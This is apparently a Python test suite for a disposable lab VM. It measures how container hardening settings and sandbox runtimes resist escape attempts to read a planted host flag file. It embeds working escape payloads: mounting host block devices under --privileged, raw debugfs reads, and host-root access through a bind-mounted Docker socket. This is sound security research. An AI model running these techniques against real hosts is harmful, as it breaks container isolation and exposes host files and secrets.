#!/usr/bin/env python3
"""Escape-lab hardening ablation & configuration-sensitivity suite.

Tests layered container hardening baselines (cap-drop + no-new-privileges,
tightened seccomp, userns-remap, and combinations), raw block-device reads via
debugfs (testing whether seccomp blocking mount(2) suffices under --privileged),
and gVisor's --host-uds=open configuration sensitivity.

Every cell runs on sandbench-esc:latest with --network none --cpus 2 --memory 2g.
A fresh random flag is planted at /root/HOST_FLAG.txt and fsync/sync'd to disk.

SAFETY: run only on the disposable lab VM (sandbox-lab-2).

Usage:
    sudo python3 security/escape_lab/hardening_matrix.py \
        --out results/raw/escape-hardening-2026-12-05 \
        --userns-sock /var/run/docker-userns.sock
"""
from __future__ import annotations

import argparse
import json
import os
import pathlib
import secrets
import subprocess
import time

FLAG_PATH = "/root/HOST_FLAG.txt"
IMAGE = "sandbench-esc:latest"
SECCOMP_TIGHT = pathlib.Path(__file__).resolve().parent / "seccomp_tight.json"

SCENARIOS: dict[str, list[str]] = {
    "default": [],
    "privileged": ["--privileged"],
    "docker_sock": ["-v", "/var/run/docker.sock:/var/run/docker.sock"],
}

# Read-only status probe executed inside every launched container so we record
# the exact kernel-enforced capabilities, seccomp mode, NoNewPrivs, and uid_map.
STATUS_PROBE = r"""python3 - <<'PY'
import json, pathlib, re
st = pathlib.Path("/proc/self/status").read_text()
fields = {}
for k in ("Uid", "Gid", "CapInh", "CapPrm", "CapEff", "CapBnd", "NoNewPrivs", "Seccomp", "Seccomp_filters"):
    m = re.search(rf"^{k}:\s*(.+)$", st, re.M)
    fields[k] = m.group(1).strip() if m else None
try:
    fields["uid_map"] = pathlib.Path("/proc/self/uid_map").read_text().strip()
except OSError:
    fields["uid_map"] = None
devs = sorted(p.name for p in pathlib.Path("/dev").iterdir())
fields["dev_count"] = len(devs)
fields["block_devs_visible"] = [d for d in devs if re.match(r"^(sd[a-z][0-9]+|vd[a-z][0-9]*|nvme[0-9]n[0-9]p[0-9]+|pmem[0-9]+)$", d)]
fields["workload_smoke_sum"] = sum(range(100))
print(json.dumps(fields))
PY"""

# T1: mount every visible block device partition and read /root/HOST_FLAG.txt.
TECH_T1_MOUNT = r"""mkdir -p /mnt/x
for d in $(ls /dev | grep -E '^(sd[a-z][0-9]+|vd[a-z][0-9]*|nvme[0-9]n[0-9]p[0-9]+|pmem[0-9]+)$'); do
  if mount -o ro /dev/$d /mnt/x 2>&1 || mount /dev/$d /mnt/x 2>&1; then
    cat /mnt/x/root/HOST_FLAG.txt 2>/dev/null || true
    umount /mnt/x 2>/dev/null || true
  fi
done
echo "t1_done"
"""

# T2: raw ext2/3/4 block-device read via debugfs (no mount(2) syscall needed).
TECH_T2_DEBUGFS = r"""for d in $(ls /dev | grep -E '^(sd[a-z][0-9]+|vd[a-z][0-9]*|nvme[0-9]n[0-9]p[0-9]+|pmem[0-9]+)$'); do
  out=$(debugfs -R "cat /root/HOST_FLAG.txt" /dev/$d 2>&1) || true
  printf '%s: %s\n' "$d" "$(printf '%s' "$out" | head -c 200)"
done
echo "t2_done"
"""

# T3: talk to bind-mounted host Docker API socket to read /root/HOST_FLAG.txt.
TECH_T3_DOCKER_SOCK = r"""python3 - <<'PY'
import http.client, json, socket, time
class C(http.client.HTTPConnection):
    def connect(self):
        self.sock = socket.socket(socket.AF_UNIX)
        self.sock.connect("/var/run/docker.sock")
def req(m, p, b=None):
    c = C("x")
    c.request(m, p, json.dumps(b) if b else None, {"Content-Type": "application/json"})
    r = c.getresponse()
    return r.status, r.read()
s, b = req("POST", "/containers/create", {
    "Image": "alpine:3.20",
    "Cmd": ["cat", "/h/root/HOST_FLAG.txt"],
    "HostConfig": {"Binds": ["/:/h:ro"], "Runtime": "runc", "NetworkMode": "none"},
})
if s >= 300:
    print("create_failed", s, b.decode("utf-8", "replace"))
else:
    cid = json.loads(b)["Id"]
    req("POST", f"/containers/{cid}/start")
    time.sleep(2)
    print(req("GET", f"/containers/{cid}/logs?stdout=1&stderr=1")[1].decode("utf-8", "replace"))
    req("DELETE", f"/containers/{cid}?force=1")
PY"""


def plant_flag() -> str:
    flag = f"FLAG{{{secrets.token_hex(12)}}}"
    with open(FLAG_PATH, "w") as f:
        f.write(flag + "\n")
        f.flush()
        os.fsync(f.fileno())
    os.sync()
    return flag


def docker_env(docker_host: str | None) -> dict[str, str]:
    env = dict(os.environ)
    if docker_host:
        env["DOCKER_HOST"] = docker_host
    return env


def start_container(
    runtime: str,
    extra_args: list[str],
    scenario: str,
    docker_host: str | None,
    attempts: int = 3,
) -> str:
    cmd = [
        "docker", "run", "-d",
        "--runtime", runtime,
        "--network", "none",
        "--cpus", "2",
        "--memory", "2g",
        *extra_args,
        *SCENARIOS[scenario],
        IMAGE, "sleep", "infinity",
    ]
    env = docker_env(docker_host)
    err = "launch failed"
    for _ in range(attempts):
        p = subprocess.run(cmd, capture_output=True, text=True, env=env)
        if p.returncode == 0:
            return p.stdout.strip()
        if p.stdout.strip():
            stop_container(p.stdout.strip(), docker_host)
        err = p.stderr.strip().splitlines()[0] if p.stderr.strip() else err
    raise RuntimeError(err)


def sh_in(cid: str, command: str, docker_host: str | None, timeout: int = 90) -> tuple[int, str]:
    try:
        p = subprocess.run(
            ["docker", "exec", cid, "sh", "-c", command],
            capture_output=True, text=True, timeout=timeout, env=docker_env(docker_host),
        )
        return p.returncode, (p.stdout + p.stderr)
    except subprocess.TimeoutExpired:
        return 124, "[timed out]"


def stop_container(cid: str, docker_host: str | None) -> None:
    subprocess.run(["docker", "rm", "-f", cid], capture_output=True, env=docker_env(docker_host))


def build_configs(seccomp_path: pathlib.Path, userns_sock: str | None) -> list[dict]:
    capdrop = ["--cap-drop", "ALL", "--security-opt", "no-new-privileges:true"]
    seccomp = ["--security-opt", f"seccomp={seccomp_path}"]
    cfgs = [
        {"name": "runc", "runtime": "runc", "extra_args": [], "docker_host": None},
        {"name": "runc-capdrop", "runtime": "runc", "extra_args": capdrop, "docker_host": None},
        {"name": "runc-seccomp", "runtime": "runc", "extra_args": seccomp, "docker_host": None},
        {"name": "runc-hardened", "runtime": "runc", "extra_args": capdrop + seccomp, "docker_host": None},
    ]
    if userns_sock:
        uh = f"unix://{userns_sock}"
        cfgs.extend([
            {"name": "runc-userns", "runtime": "runc", "extra_args": [], "docker_host": uh},
            {"name": "runc-userns-hardened", "runtime": "runc", "extra_args": capdrop + seccomp, "docker_host": uh},
        ])
    cfgs.extend([
        {"name": "runsc", "runtime": "runsc", "extra_args": [], "docker_host": None},
        {"name": "runsc-hostuds", "runtime": "runsc-hostuds", "extra_args": [], "docker_host": None},
        {"name": "runsc-kvm", "runtime": "runsc-kvm", "extra_args": [], "docker_host": None},
        {"name": "runsc-kvm-hostuds", "runtime": "runsc-kvm-hostuds", "extra_args": [], "docker_host": None},
        {"name": "kata-clh", "runtime": "kata-clh", "extra_args": [], "docker_host": None},
        {"name": "kata-qemu", "runtime": "kata-qemu", "extra_args": [], "docker_host": None},
        {"name": "kata-dragonball", "runtime": "kata-dragonball", "extra_args": [], "docker_host": None},
    ])
    return cfgs


def collect_host_info() -> dict:
    def sh(cmd: str) -> str:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True).stdout.strip()
    return {
        "hostname": os.uname().nodename,
        "kernel": os.uname().release,
        "os": sh(". /etc/os-release && echo \"$PRETTY_NAME\""),
        "docker": sh("docker version --format '{{.Server.Version}}'"),
        "runsc": sh("runsc --version | head -1"),
        "kata": sh("/opt/kata/runtime-rs/bin/containerd-shim-kata-v2 --version 2>&1 | tr '\\n' ' '"),
        "image": IMAGE,
        "limits": ["--network", "none", "--cpus", "2", "--memory", "2g"],
    }


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", required=True)
    ap.add_argument("--seccomp", default=str(SECCOMP_TIGHT))
    ap.add_argument("--userns-sock", default="/var/run/docker-userns.sock")
    ap.add_argument("--only", default="", help="comma-separated config names to run")
    args = ap.parse_args()

    out = pathlib.Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    (out / "host.json").write_text(json.dumps(collect_host_info(), indent=2) + "\n")

    seccomp_path = pathlib.Path(args.seccomp).resolve()
    if not seccomp_path.exists():
        raise SystemExit(f"Missing seccomp profile: {seccomp_path}")

    userns_sock = args.userns_sock if args.userns_sock and pathlib.Path(args.userns_sock).exists() else None
    configs = build_configs(seccomp_path, userns_sock)
    if args.only:
        want = set(args.only.split(","))
        configs = [c for c in configs if c["name"] in want]

    flag = plant_flag()
    out_jsonl = out / "escape_hardening.jsonl"
    # Overwrite cleanly on a fresh run unless --only is used
    mode = "a" if args.only else "w"
    with out_jsonl.open(mode) as f:
        for cfg in configs:
            for sc in SCENARIOS:
                rec: dict = {
                    "ts": round(time.time(), 3),
                    "config": cfg["name"],
                    "runtime": cfg["runtime"],
                    "extra_args": cfg["extra_args"],
                    "userns_daemon": cfg["docker_host"] is not None,
                    "scenario": sc,
                    "launch_failed": False,
                    "status_probe": None,
                    "techniques": {},
                    "escaped": False,
                }
                try:
                    cid = start_container(cfg["runtime"], cfg["extra_args"], sc, cfg["docker_host"])
                except RuntimeError as e:
                    rec["launch_failed"] = True
                    rec["launch_error"] = str(e)[:500]
                else:
                    try:
                        prc, pout = sh_in(cid, STATUS_PROBE, cfg["docker_host"], timeout=30)
                        try:
                            rec["status_probe"] = json.loads(pout.strip().splitlines()[-1])
                        except Exception:
                            rec["status_probe"] = {"raw_rc": prc, "raw": pout[:400]}

                        if sc in ("default", "privileged"):
                            techs = [("T1_mount", TECH_T1_MOUNT), ("T2_raw_debugfs", TECH_T2_DEBUGFS)]
                        else:
                            techs = [("T3_docker_sock", TECH_T3_DOCKER_SOCK)]

                        for tname, tcmd in techs:
                            trc, tout = sh_in(cid, tcmd, cfg["docker_host"], timeout=90)
                            hit = flag in tout
                            rec["techniques"][tname] = {
                                "escaped": hit,
                                "rc": trc,
                                "evidence": tout.replace(flag, "<FLAG>")[-500:],
                            }
                            if hit:
                                rec["escaped"] = True
                    finally:
                        stop_container(cid, cfg["docker_host"])

                f.write(json.dumps(rec) + "\n")
                f.flush()
                t_summary = {k: v["escaped"] for k, v in rec["techniques"].items()}
                probe = rec["status_probe"] or {}
                print(
                    f"{cfg['name']:22s} {sc:11s} launch_fail={str(rec['launch_failed']):5s} "
                    f"escaped={str(rec['escaped']):5s} techs={t_summary} "
                    f"seccomp={probe.get('Seccomp')} capEff={probe.get('CapEff')} nnp={probe.get('NoNewPrivs')}",
                    flush=True,
                )


if __name__ == "__main__":
    main()
